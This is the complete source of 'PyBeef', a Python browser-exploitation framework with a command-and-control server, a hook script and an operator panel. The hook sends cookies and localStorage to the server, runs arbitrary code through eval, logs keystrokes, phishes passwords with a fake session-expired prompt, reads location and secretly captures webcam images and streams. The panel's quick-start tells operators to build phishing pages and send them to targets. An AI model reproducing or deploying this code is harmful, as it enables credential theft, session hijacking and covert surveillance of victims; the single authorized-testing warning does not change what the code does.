#!/usr/bin/env python3
"""
PyBeef - Simple Browser Exploitation Framework
WARNING: For authorized testing only!
"""

import http.server
import socketserver
import json
import threading
import time
from urllib.parse import parse_qs, urlparse
from datetime import datetime

# Global storage
hooked_browsers = {}
commands_queue = {}
results = {}

class BeefHandler(http.server.SimpleHTTPRequestHandler):
    
    def do_GET(self):
        parsed_path = urlparse(self.path)
        
        # Serve the hook script
        if parsed_path.path == '/hook.js':
            self.send_hook_script()
        
        # Admin panel
        elif parsed_path.path == '/admin' or parsed_path.path == '/':
            self.send_admin_panel()
        
        # Get hooked browsers list
        elif parsed_path.path == '/api/browsers':
            self.send_json_response(list(hooked_browsers.values()))
        
        # Get results for specific browser
        elif parsed_path.path.startswith('/api/results/'):
            browser_id = parsed_path.path.split('/')[-1]
            self.send_json_response(results.get(browser_id, []))
        
        # Get commands for specific browser
        elif parsed_path.path.startswith('/api/poll/'):
            browser_id = parsed_path.path.split('/')[-1]
            self.handle_poll(browser_id)
        
        # Demo page for testing
        elif parsed_path.path == '/demo':
            self.send_demo_page()
        
        else:
            super().do_GET()
    
    def do_POST(self):
        parsed_path = urlparse(self.path)
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        # Browser check-in
        if parsed_path.path == '/api/checkin':
            self.handle_checkin(post_data)
        
        # Command execution
        elif parsed_path.path == '/api/execute':
            self.handle_execute(post_data)
        
        # Result submission
        elif parsed_path.path == '/api/result':
            self.handle_result(post_data)
    
    def send_hook_script(self):
        """Send the malicious hook JavaScript"""
        hook_js = f"""
(function() {{
    const BEEF_SERVER = window.location.origin;
    const BROWSER_ID = 'beef_' + Math.random().toString(36).substr(2, 9);
    
    // Browser fingerprint
    function getFingerprint() {{
        return {{
            id: BROWSER_ID,
            url: window.location.href,
            title: document.title,
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            screenResolution: screen.width + 'x' + screen.height,
            cookies: document.cookie,
            ip: 'unknown',
            timestamp: new Date().toISOString()
        }};
    }}
    
    // Check in with server
    function checkin() {{
        fetch(BEEF_SERVER + '/api/checkin', {{
            method: 'POST',
            headers: {{'Content-Type': 'application/json'}},
            body: JSON.stringify(getFingerprint())
        }}).catch(e => console.error('Checkin error:', e));
    }}
    
    // Poll for commands
    function poll() {{
        fetch(BEEF_SERVER + '/api/poll/' + BROWSER_ID)
            .then(r => r.json())
            .then(commands => {{
                commands.forEach(cmd => executeCommand(cmd));
            }})
            .catch(e => console.error('Poll error:', e));
    }}
    
    // Execute command
    function executeCommand(cmd) {{
        let result = '';
        try {{
            switch(cmd.type) {{
                case 'eval':
                    result = String(eval(cmd.code));
                    break;
                case 'alert':
                    alert(cmd.message);
                    result = 'Alert shown: ' + cmd.message;
                    break;
                case 'redirect':
                    window.location.href = cmd.url;
                    result = 'Redirected to ' + cmd.url;
                    break;
                case 'get_cookies':
                    result = document.cookie || 'No cookies found';
                    break;
                case 'get_localstorage':
                    result = JSON.stringify(localStorage);
                    break;
                case 'keylog':
                    startKeylogger();
                    result = '⌨️ Keylogger started';
                    break;
                case 'get_location':
                    getLocation(cmd.id);
                    return;
                case 'phish':
                    phishCredentials(cmd.site || 'this site', cmd.id);
                    return;
                case 'webcam_snap':
                    captureWebcam(cmd.id);
                    return;
                case 'webcam_stream':
                    startWebcamStream(cmd.id);
                    return;
                default:
                    result = 'Unknown command: ' + cmd.type;
            }}
            sendResult(cmd.id, result);
        }} catch(e) {{
            sendResult(cmd.id, '❌ Error: ' + e.message);
        }}
    }}
    
    // Send result back
    function sendResult(cmdId, result) {{
        fetch(BEEF_SERVER + '/api/result', {{
            method: 'POST',
            headers: {{'Content-Type': 'application/json'}},
            body: JSON.stringify({{
                browserId: BROWSER_ID,
                commandId: cmdId,
                result: String(result),
                timestamp: new Date().toISOString()
            }})
        }}).catch(e => console.error('Result error:', e));
    }}
    
    // Get geolocation
    function getLocation(cmdId) {{
        if(navigator.geolocation) {{
            navigator.geolocation.getCurrentPosition(
                function(position) {{
                    const loc = {{
                        latitude: position.coords.latitude,
                        longitude: position.coords.longitude,
                        accuracy: position.coords.accuracy + ' meters',
                        altitude: position.coords.altitude || 'N/A',
                        timestamp: new Date().toISOString(),
                        googleMapsUrl: 'https://www.google.com/maps?q=' + position.coords.latitude + ',' + position.coords.longitude
                    }};
                    sendResult(cmdId, '📍 Location:\\n' + JSON.stringify(loc, null, 2));
                }},
                function(error) {{
                    let errorMsg = '';
                    switch(error.code) {{
                        case 1: errorMsg = 'User denied location access'; break;
                        case 2: errorMsg = 'Location unavailable'; break;
                        case 3: errorMsg = 'Location request timeout'; break;
                        default: errorMsg = error.message;
                    }}
                    sendResult(cmdId, '❌ Location error: ' + errorMsg);
                }}
            );
        }} else {{
            sendResult(cmdId, '❌ Geolocation not supported by this browser');
        }}
    }}
    
    // Keylogger
    let keystrokes = [];
    let keylogActive = false;
    function startKeylogger() {{
        if(keylogActive) return;
        keylogActive = true;
        
        document.addEventListener('keypress', function(e) {{
            keystrokes.push(e.key);
            if(keystrokes.length >= 50) {{
                sendResult('keylog_' + Date.now(), '⌨️ Keystrokes: ' + keystrokes.join(''));
                keystrokes = [];
            }}
        }});
        
        // Send remaining keystrokes every 10 seconds
        setInterval(function() {{
            if(keystrokes.length > 0) {{
                sendResult('keylog_' + Date.now(), '⌨️ Keystrokes: ' + keystrokes.join(''));
                keystrokes = [];
            }}
        }}, 10000);
    }}
    
    // Credential phishing
    function phishCredentials(site, cmdId) {{
        const password = prompt('Session expired. Please re-enter your password for ' + site + ':');
        if(password) {{
            sendResult(cmdId, '🎣 Phished Password for ' + site + ': ' + password);
        }} else {{
            sendResult(cmdId, 'ℹ️ User cancelled password prompt');
        }}
    }}
    
    // Webcam capture
    let webcamStream = null;
    function captureWebcam(cmdId) {{
        if(!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {{
            sendResult(cmdId, '❌ Webcam API not supported');
            return;
        }}
        
        navigator.mediaDevices.getUserMedia({{ video: true }})
            .then(function(stream) {{
                webcamStream = stream;
                const video = document.createElement('video');
                video.style.display = 'none';
                video.setAttribute('playsinline', '');
                video.setAttribute('autoplay', '');
                document.body.appendChild(video);
                video.srcObject = stream;
                video.play();
                
                // Wait for video to be ready
                video.onloadedmetadata = function() {{
                    setTimeout(function() {{
                        const canvas = document.createElement('canvas');
                        canvas.width = video.videoWidth || 640;
                        canvas.height = video.videoHeight || 480;
                        const ctx = canvas.getContext('2d');
                        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                        
                        // Get image as base64
                        const imageData = canvas.toDataURL('image/jpeg', 0.8);
                        
                        // Stop camera
                        stream.getTracks().forEach(track => track.stop());
                        document.body.removeChild(video);
                        
                        // Send image
                        sendResult(cmdId, '📷 WEBCAM_IMAGE:' + imageData);
                    }}, 1000);
                }};
            }})
            .catch(function(error) {{
                let errorMsg = error.name === 'NotAllowedError' ? 'User denied camera access' : error.message;
                sendResult(cmdId, '❌ Webcam access denied: ' + errorMsg);
            }});
    }}
    
    // Webcam streaming
    let streamInterval = null;
    let streamVideo = null;
    function startWebcamStream(cmdId) {{
        if(!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {{
            sendResult(cmdId, '❌ Webcam API not supported');
            return;
        }}
        
        // If already streaming, stop it
        if(streamInterval) {{
            clearInterval(streamInterval);
            streamInterval = null;
            if(webcamStream) {{
                webcamStream.getTracks().forEach(track => track.stop());
                webcamStream = null;
            }}
            if(streamVideo) {{
                document.body.removeChild(streamVideo);
                streamVideo = null;
            }}
            sendResult(cmdId, '⏹️ Webcam stream stopped');
            return;
        }}
        
        navigator.mediaDevices.getUserMedia({{ video: true }})
            .then(function(stream) {{
                webcamStream = stream;
                streamVideo = document.createElement('video');
                streamVideo.style.display = 'none';
                streamVideo.setAttribute('playsinline', '');
                streamVideo.setAttribute('autoplay', '');
                document.body.appendChild(streamVideo);
                streamVideo.srcObject = stream;
                streamVideo.play();
                
                sendResult(cmdId, '📹 Webcam stream started (capturing every 3 seconds)');
                
                // Capture frame every 3 seconds
                streamInterval = setInterval(function() {{
                    const canvas = document.createElement('canvas');
                    canvas.width = streamVideo.videoWidth || 640;
                    canvas.height = streamVideo.videoHeight || 480;
                    const ctx = canvas.getContext('2d');
                    ctx.drawImage(streamVideo, 0, 0, canvas.width, canvas.height);
                    const imageData = canvas.toDataURL('image/jpeg', 0.6);
                    sendResult('stream_' + Date.now(), '📹 STREAM_FRAME:' + imageData);
                }}, 3000);
            }})
            .catch(function(error) {{
                let errorMsg = error.name === 'NotAllowedError' ? 'User denied camera access' : error.message;
                sendResult(cmdId, '❌ Webcam access denied: ' + errorMsg);
            }});
    }}
    
    // Initialize
    checkin();
    setInterval(poll, 3000); // Poll every 3 seconds
    
    console.log('[PyBeef] Browser hooked - ID: ' + BROWSER_ID);
}})();
"""
        self.send_response(200)
        self.send_header('Content-type', 'application/javascript')
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(hook_js.encode())
    
    def send_admin_panel(self):
        """Send the admin control panel"""
        admin_html = """
<!DOCTYPE html>
<html>
<head>
    <title>PyBeef Admin Panel</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Courier New', monospace; background: #0a0e27; color: #00ff00; }
        .header { background: #1a1e37; padding: 20px; border-bottom: 2px solid #00ff00; }
        .header h1 { color: #00ff00; text-shadow: 0 0 10px #00ff00; }
        .container { display: flex; height: calc(100vh - 80px); }
        .browsers { width: 300px; background: #0f1329; border-right: 2px solid #00ff00; overflow-y: auto; }
        .browser-item { padding: 15px; border-bottom: 1px solid #1a1e37; cursor: pointer; transition: all 0.3s; }
        .browser-item:hover { background: #1a1e37; }
        .browser-item.active { background: #1a1e37; border-left: 3px solid #00ff00; }
        .main { flex: 1; padding: 20px; overflow-y: auto; }
        .commands { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 15px; margin-bottom: 30px; }
        .cmd-btn { padding: 15px; background: #1a1e37; border: 2px solid #00ff00; color: #00ff00; cursor: pointer; font-family: inherit; font-size: 14px; transition: all 0.3s; }
        .cmd-btn:hover { background: #00ff00; color: #0a0e27; transform: translateY(-2px); box-shadow: 0 5px 15px rgba(0,255,0,0.3); }
        .cmd-btn.danger { border-color: #ff4444; color: #ff4444; }
        .cmd-btn.danger:hover { background: #ff4444; color: white; }
        .results { background: #0f1329; padding: 20px; border: 2px solid #00ff00; border-radius: 5px; max-height: 500px; overflow-y: auto; }
        .result-item { padding: 10px; margin: 5px 0; background: #1a1e37; border-left: 3px solid #00ff00; word-wrap: break-word; }
        .timestamp { color: #666; font-size: 12px; }
        #customCode { width: 100%; height: 100px; background: #0f1329; color: #00ff00; border: 2px solid #00ff00; padding: 10px; font-family: 'Courier New', monospace; margin-top: 10px; resize: vertical; }
        .stats { display: grid; grid-template-columns: repeat(3, 1fr); gap: 15px; margin-bottom: 20px; }
        .stat-box { background: #1a1e37; padding: 15px; border: 2px solid #00ff00; text-align: center; }
        .stat-number { font-size: 32px; font-weight: bold; color: #00ff00; text-shadow: 0 0 10px #00ff00; }
        .stat-label { font-size: 14px; color: #888; margin-top: 5px; }
        .browser-details { color: #888; font-size: 12px; margin-top: 5px; }
    </style>
</head>
<body>
    <div class="header">
        <h1>🐮 PyBeef Admin Panel</h1>
        <p>Browser Exploitation Framework v2.0 - Now with Webcam!</p>
    </div>
    
    <div class="container">
        <div class="browsers">
            <h3 style="padding: 15px; border-bottom: 2px solid #00ff00;">Hooked Browsers (<span id="browserCount">0</span>)</h3>
            <div id="browserList"></div>
        </div>
        
        <div class="main">
            <div class="stats">
                <div class="stat-box">
                    <div class="stat-number" id="totalBrowsers">0</div>
                    <div class="stat-label">Total Hooked</div>
                </div>
                <div class="stat-box">
                    <div class="stat-number" id="commandsSent">0</div>
                    <div class="stat-label">Commands Sent</div>
                </div>
                <div class="stat-box">
                    <div class="stat-number" id="resultsReceived">0</div>
                    <div class="stat-label">Results Received</div>
                </div>
            </div>
            
            <div id="browserInfo" style="display: none;">
                <h2>Commands</h2>
                <div class="commands">
                    <button class="cmd-btn" onclick="sendCommand('alert', {message: 'You have been hacked!'})">🚨 Alert Box</button>
                    <button class="cmd-btn" onclick="sendCommand('get_cookies', {})">🍪 Get Cookies</button>
                    <button class="cmd-btn" onclick="sendCommand('get_localstorage', {})">💾 Get LocalStorage</button>
                    <button class="cmd-btn" onclick="sendCommand('redirect', {url: 'https://google.com'})">🔄 Redirect</button>
                    <button class="cmd-btn" onclick="sendCommand('keylog', {})">⌨️ Start Keylogger</button>
                    <button class="cmd-btn" onclick="sendCommand('get_location', {})">📍 Get Location</button>
                    <button class="cmd-btn" onclick="sendCommand('phish', {site: 'Banking Site'})">🎣 Phish Password</button>
                    <button class="cmd-btn danger" onclick="sendCommand('webcam_snap', {})">📷 Webcam Snapshot</button>
                    <button class="cmd-btn danger" onclick="sendCommand('webcam_stream', {})">📹 Webcam Stream</button>
                    <button class="cmd-btn" onclick="sendCommand('eval', {code: 'alert(document.domain)'})">🌐 Show Domain</button>
                </div>
                
                <h3>Custom JavaScript:</h3>
                <textarea id="customCode" placeholder="Enter custom JavaScript code...
Examples:
- alert('Hello from PyBeef!');
- document.body.style.background='red';
- console.log(navigator.userAgent);
- window.location.href='https://example.com';"></textarea>
                <button class="cmd-btn" style="width: 100%; margin-top: 10px;" onclick="executeCustom()">⚡ Execute Custom Code</button>
                
                <h3 style="margin-top: 30px;">Results:</h3>
                <div class="results" id="results">
                    <p style="color: #666; text-align: center;">No results yet. Send a command to get started.</p>
                </div>
            </div>
            
            <div id="noSelection" style="text-align: center; padding: 50px; color: #666;">
                <h2>🎯 Select a hooked browser to begin</h2>
                <p style="margin: 20px 0;">Demo page: <a href="/demo" style="color: #00ff00; text-decoration: none;" target="_blank">Open Demo</a></p>
                <p style="font-size: 14px; color: #444;">Send victims to your phishing pages to hook their browsers</p>
                <div style="margin-top: 30px; padding: 20px; background: #0f1329; border: 1px solid #1a1e37; border-radius: 5px; text-align: left;">
                    <h3 style="color: #00ff00;">Quick Start:</h3>
                    <ol style="color: #888; margin-left: 20px; margin-top: 10px; line-height: 1.8;">
                        <li>Create phishing pages with hook script</li>
                        <li>Share URLs with targets</li>
                        <li>Watch browsers appear here</li>
                        <li>Select browser and send commands</li>
                        <li>View results in real-time</li>
                    </ol>
                </div>
            </div>
        </div>
    </div>
    
    <script>
        let selectedBrowser = null;
        let commandCount = 0;
        let resultCount = 0;
        let lastResultCount = 0;
        
        function loadBrowsers() {
            fetch('/api/browsers')
                .then(r => r.json())
                .then(browsers => {
                    document.getElementById('browserCount').textContent = browsers.length;
                    document.getElementById('totalBrowsers').textContent = browsers.length;
                    
                    const list = document.getElementById('browserList');
                    if(browsers.length === 0) {
                        list.innerHTML = '<p style="padding: 20px; color: #666; text-align: center;">No hooked browsers yet</p>';
                        return;
                    }
                    
                    list.innerHTML = browsers.map(b => `
                        <div class="browser-item ${selectedBrowser === b.id ? 'active' : ''}" onclick="selectBrowser('${b.id}')">
                            <strong style="color: #00ff00;">${b.id}</strong>
                            <div class="browser-details">
                                <div>🌐 ${b.platform}</div>
                                <div>📱 ${b.userAgent.substring(0, 35)}...</div>
                                <div>📄 ${b.url.substring(0, 40)}${b.url.length > 40 ? '...' : ''}</div>
                                <div class="timestamp">⏰ ${new Date(b.timestamp).toLocaleString()}</div>
                            </div>
                        </div>
                    `).join('');
                })
                .catch(e => console.error('Error loading browsers:', e));
        }
        
        function loadResults() {
            if(!selectedBrowser) return;
            
            fetch('/api/results/' + selectedBrowser)
                .then(r => r.json())
                .then(data => {
                    if(data.length > lastResultCount) {
                        // New results arrived
                        const newResults = data.slice(lastResultCount);
                        
                        // Clear "no results" message
                        const resultsDiv = document.getElementById('results');
                        if(resultsDiv.querySelector('p')) {
                            resultsDiv.innerHTML = '';
                        }
                        
                        newResults.forEach(r => {
                            addResult(r.result, r.timestamp);
                        });
                        lastResultCount = data.length;
                    }
                })
                .catch(e => console.error('Error loading results:', e));
        }
        
        function selectBrowser(id) {
            selectedBrowser = id;
            lastResultCount = 0;
            document.getElementById('results').innerHTML = '<p style="color: #666; text-align: center;">Loading results...</p>';
            document.getElementById('browserInfo').style.display = 'block';
            document.getElementById('noSelection').style.display = 'none';
            loadBrowsers();
            loadResults();
        }
        
        function sendCommand(type, params) {
            if(!selectedBrowser) {
                alert('Select a browser first!');
                return;
            }
            
            fetch('/api/execute', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({
                    browserId: selectedBrowser,
                    command: { id: Date.now(), type, ...params }
                })
            }).then(() => {
                commandCount++;
                document.getElementById('commandsSent').textContent = commandCount;
                addResult('✅ Command sent: ' + type, new Date().toISOString());
            }).catch(e => {
                alert('Failed to send command: ' + e.message);
            });
        }
        
        function executeCustom() {
            const code = document.getElementById('customCode').value.trim();
            if(!code) {
                alert('Enter some code first!');
                return;
            }
            sendCommand('eval', {code});
            document.getElementById('customCode').value = '';
        }
        
        function addResult(text, timestamp) {
            const resultsDiv = document.getElementById('results');
            
            // Clear "no results" message if exists
            if(resultsDiv.querySelector('p') && resultsDiv.children.length === 1) {
                resultsDiv.innerHTML = '';
            }
            
            const item = document.createElement('div');
            item.className = 'result-item';
            
            // Check if result contains an image
            let content = '';
            if(text.includes('WEBCAM_IMAGE:') || text.includes('STREAM_FRAME:')) {
                const parts = text.split(':');
                const label = parts[0];
                const imageData = parts.slice(1).join(':');
                
                content = `
                    <div class="timestamp">${new Date(timestamp).toLocaleString()}</div>
                    <div style="color: #ff4444; font-weight: bold; margin: 5px 0;">${escapeHtml(label)}</div>
                    <img src="${imageData}" style="max-width: 100%; margin-top: 10px; border: 2px solid #ff4444; border-radius: 5px; box-shadow: 0 0 20px rgba(255,68,68,0.3);" />
                    <div style="margin-top: 10px;">
                        <a href="${imageData}" download="webcam_${Date.now()}.jpg" style="color: #00ff00; text-decoration: none; padding: 8px 16px; background: #1a1e37; border: 1px solid #00ff00; border-radius: 3px; display: inline-block;">💾 Download Image</a>
                    </div>
                `;
            } else {
                content = `
                    <div class="timestamp">${new Date(timestamp).toLocaleString()}</div>
                    <div style="white-space: pre-wrap; word-wrap: break-word; max-width: 100%; margin-top: 5px;">${escapeHtml(text)}</div>
                `;
            }
            
            item.innerHTML = content;
            resultsDiv.insertBefore(item, resultsDiv.firstChild);
            
            resultCount++;
            document.getElementById('resultsReceived').textContent = resultCount;
        }
        
        function escapeHtml(text) {
            const div = document.createElement('div');
            div.textContent = text;
            return div.innerHTML;
        }
        
        // Auto-refresh
        setInterval(loadBrowsers, 2000);
        setInterval(loadResults, 2000);
        loadBrowsers();
        
        // Keyboard shortcut for custom code execution
        document.addEventListener('keydown', function(e) {
            if(e.ctrlKey && e.key === 'Enter') {
                executeCustom();
            }
        });
    </script>
</body>
</html>
"""
        self.send_response(200)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        self.wfile.write(admin_html.encode())
    
    def send_demo_page(self):
        """Send a demo page for testing"""
        demo_html = """
<!DOCTYPE html>
<html>
<head>
    <title>Demo Page - PyBeef Test</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        body { font-family: Arial, sans-serif; max-width: 800px; margin: 50px auto; padding: 20px; background: #f5f5f5; }
        h1 { color: #333; }
        .alert { background: #fff3cd; border-left: 4px solid #ffc107; padding: 15px; margin: 20px 0; border-radius: 5px; }
        .box { background: white; padding: 20px; border-radius: 5px; margin: 20px 0; box-shadow: 0 2px 5px rgba(0,0,0,0.1); }
        ul { line-height: 1.8; }
        input { width: 100%; padding: 10px; border: 1px solid #ddd; border-radius: 3px; box-sizing: border-box; font-size: 16px; }
        .note { color: #666; font-size: 14px; margin-top: 10px; font-style: italic; }
    </style>
</head>
<body>
    <h1>🐮 Welcome to PyBeef Demo</h1>
    <div class="alert">
        <strong>⚠️ This page is hooked!</strong><br>
        This browser is now under PyBeef control. Check the admin panel to see it and send commands.
    </div>
    
    <div class="box">
        <h2>What can PyBeef do?</h2>
        <ul>
            <li>📍 Get your location (GPS coordinates)</li>
            <li>🍪 Steal cookies and session data</li>
            <li>⌨️ Log everything you type</li>
            <li>📷 Capture webcam photos</li>
            <li>📹 Stream webcam video</li>
            <li>🎣 Phish passwords with fake prompts</li>
            <li>🔄 Redirect you to other pages</li>
            <li>💻 Execute custom JavaScript</li>
            <li>💾 Access localStorage data</li>
        </ul>
    </div>
    
    <div class="box">
        <h3>🧪 Try it out:</h3>
        <p>Type something here to test the keylogger:</p>
        <input type="text" placeholder="Type here and watch it get captured..." id="testInput">
        <p class="note">Whatever you type will be sent to the attacker's admin panel</p>
    </div>
    
    <div class="box">
        <h3>🔒 Security Note:</h3>
        <p>This is a demonstration of browser exploitation techniques. In a real attack scenario:</p>
        <ul>
            <li>You wouldn't know the page is hooked</li>
            <li>The attacker could see everything you do</li>
            <li>Your data could be stolen silently</li>
            <li>Your webcam could be activated</li>
        </ul>
        <p><strong>Always verify URLs and only visit trusted websites!</strong></p>
    </div>
    
    <script src="/hook.js"></script>
    <script>
        // Add visual feedback for demo
        document.getElementById('testInput').addEventListener('input', function() {
            console.log('Keystrokes being logged:', this.value);
        });
    </script>
</body>
</html>
"""
        self.send_response(200)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        self.wfile.write(demo_html.encode())
    
    def handle_checkin(self, data):
        """Handle browser check-in"""
        browser_info = json.loads(data.decode())
        browser_id = browser_info['id']
        hooked_browsers[browser_id] = browser_info
        commands_queue[browser_id] = []
        results[browser_id] = []
        
        print(f"[+] New browser hooked: {browser_id}")
        print(f"    URL: {browser_info['url']}")
        print(f"    UA: {browser_info['userAgent'][:60]}...")
        print(f"    Platform: {browser_info['platform']}")
        
        self.send_json_response({"status": "ok"})
    
    def handle_poll(self, browser_id):
        """Send pending commands to browser"""
        if browser_id in commands_queue:
            commands = commands_queue[browser_id]
            commands_queue[browser_id] = []
            self.send_json_response(commands)
        else:
            self.send_json_response([])
    
    def handle_execute(self, data):
        """Queue command for execution"""
        req = json.loads(data.decode())
        browser_id = req['browserId']
        command = req['command']
        
        if browser_id in commands_queue:
            commands_queue[browser_id].append(command)
            print(f"[+] Command queued for {browser_id}: {command['type']}")
        
        self.send_json_response({"status": "queued"})
    
    def handle_result(self, data):
        """Receive command results"""
        result = json.loads(data.decode())
        browser_id = result['browserId']
        
        # Store results
        if browser_id not in results:
            results[browser_id] = []
        
        results[browser_id].append({
            'commandId': result.get('commandId', 'unknown'),
            'result': result['result'],
            'timestamp': result['timestamp']
        })
        
        # Print result (truncate if it's an image)
        result_text = result['result']
        if 'WEBCAM_IMAGE:' in result_text or 'STREAM_FRAME:' in result_text:
            print(f"[+] 📷 Webcam image received from {browser_id}")
        else:
            print(f"[+] Result from {browser_id}:")
            print(f"    {result_text[:150]}{'...' if len(result_text) > 150 else ''}")
        
        self.send_json_response({"status": "received"})
    
    def send_json_response(self, data):
        """Send JSON response"""
        self.send_response(200)
        self.send_header('Content-type', 'application/json')
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(json.dumps(data).encode())
    
    def log_message(self, format, *args):
        """Suppress default logging"""
        pass

def run_server(port=9000):
    """Run the PyBeef server"""
    print("""
    ╔═══════════════════════════════════════╗
    ║   🐮 PyBeef - Browser Exploitation   ║
    ║          Framework v2.0              ║
    ║        NOW WITH WEBCAM! 📷📹          ║
    ╚═══════════════════════════════════════╝
    """)
    
    print(f"[*] Starting server on port {port}...")
    print(f"[*] Admin Panel: http://localhost:{port}/admin")
    print(f"[*] Hook Script: http://localhost:{port}/hook.js")
    print(f"[*] Demo Page: http://localhost:{port}/demo")
    print(f"\n[*] Waiting for browsers to connect...")
    print(f"[!] WARNING: Use only on systems you own or have permission to test!\n")
    
    with socketserver.TCPServer(("", port), BeefHandler) as httpd:
        try:
            httpd.serve_forever()
        except KeyboardInterrupt:
            print("\n[*] Shutting down server...")

if __name__ == "__main__":
    run_server(9000)